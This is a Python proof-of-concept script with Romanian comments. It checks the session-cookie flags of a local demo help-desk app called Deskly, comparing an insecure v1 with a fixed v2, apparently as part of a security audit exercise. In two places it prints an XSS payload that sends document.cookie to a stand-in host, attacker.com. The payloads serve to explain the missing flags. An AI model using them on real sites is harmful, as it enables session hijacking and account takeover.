import requests
import argparse


def check_cookie_flags(target: str, email: str, password: str):
    print(f"\n{'='*60}")
    print(f"[PoC] Verificare Cookie Flags – Deskly v1 vs v2")
    print(f"{'='*60}\n")

    session = requests.Session()

    # Login pe v1
    resp = session.post(
        f"{target}/login",
        data={"email": email, "password": password},
        allow_redirects=False,
        timeout=5
    )

    print(f"[v1] Status login: {resp.status_code}")
    print(f"[v1] Set-Cookie headers:\n")

    for cookie in session.cookies:
        print(f"  Cookie: {cookie.name}")
        print(f"    Value:    {cookie.value[:40]}...")
        print(f"    HttpOnly: {cookie.has_nonstandard_attr('HttpOnly') or cookie._rest.get('HttpOnly') is not None}")
        print(f"    Secure:   {cookie.secure}")
        print(f"    SameSite: {cookie._rest.get('SameSite', 'None (lipsă!)')}")
        print(f"    Expires:  {cookie.expires or 'Session (fără expirare explicită)'}")
        print()

    raw_headers = resp.headers.get("Set-Cookie", "")
    print(f"  Raw Set-Cookie header: {raw_headers}")

    # Analiza
    print(f"\n[Analiză v1]:")
    if "HttpOnly" not in raw_headers:
        print(f"  ✗ HttpOnly LIPSĂ → cookie accesibil prin document.cookie în JavaScript")
        print(f"    Payload XSS: <script>fetch('http://attacker.com/steal?c='+document.cookie)</script>")
    if "Secure" not in raw_headers:
        print(f"  ✗ Secure LIPSĂ → cookie trimis și pe HTTP (fără TLS)")
    if "SameSite" not in raw_headers:
        print(f"  ✗ SameSite LIPSĂ → cookie trimis și pe requests cross-site → risc CSRF")


def simulate_xss_session_theft():
    print(f"\n{'='*60}")
    print(f"[PoC] Simulare XSS Session Theft (conceptual)")
    print(f"{'='*60}\n")

    print("Scenariu:")
    print("  1. Atacatorul injectează în descrierea unui ticket (v1, fără escapare):")
    print()
    print('     <script>')
    print('       var stolen = document.cookie;')
    print('       fetch("http://attacker.com/steal?session=" + stolen);')
    print('     </script>')
    print()
    print("  2. Victima (Manager) vizualizează ticket-ul → cookie-ul este trimis atacatorului.")
    print("  3. Atacatorul folosește cookie-ul pentru a accesa aplicația ca victima.")
    print()
    print("[v1] Cookie 'session_demo' → httponly=False → VULNERABIL la XSS Session Theft")
    print("[v2] Cookie 'session' → HttpOnly=True, SameSite=Lax → JavaScript nu poate accesa")


def check_v2_cookies(target_v2: str, email: str, password: str):
    print(f"\n{'='*60}")
    print(f"[Re-test] Verificare cookie flags v2 (port 5001)")
    print(f"{'='*60}\n")

    session = requests.Session()
    try:
        resp = session.post(
            f"{target_v2}/login",
            data={"email": email, "password": password},
            allow_redirects=False,
            timeout=5
        )
        raw = resp.headers.get("Set-Cookie", "")
        print(f"  Raw Set-Cookie: {raw}")

        checks = {
            "HttpOnly": "HttpOnly" in raw,
            "SameSite": "SameSite" in raw,
        }
        for flag, present in checks.items():
            status = "✓" if present else "✗"
            print(f"  [{status}] {flag}: {'prezent' if present else 'LIPSĂ'}")

        print(f"\n  Concluzie: v2 {'✓ securizat' if all(checks.values()) else '✗ necesită ajustări'}")
    except Exception as e:
        print(f"  [!] v2 nu este accesibil: {e}")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="PoC Session Flags – Deskly")
    parser.add_argument("--target", default="http://127.0.0.1:5000", help="URL v1")
    parser.add_argument("--target-v2", default="http://127.0.0.1:5001", help="URL v2")
    parser.add_argument("--email", default="admin@deskly.com", help="Email test")
    parser.add_argument("--password", default="parola_test", help="Parolă test")
    args = parser.parse_args()

    print("\n[!] ATENȚIE: Demonstrație educațională – nu utilizați pe sisteme reale.")

    check_cookie_flags(args.target, args.email, args.password)
    simulate_xss_session_theft()
    check_v2_cookies(args.target_v2, args.email, args.password)
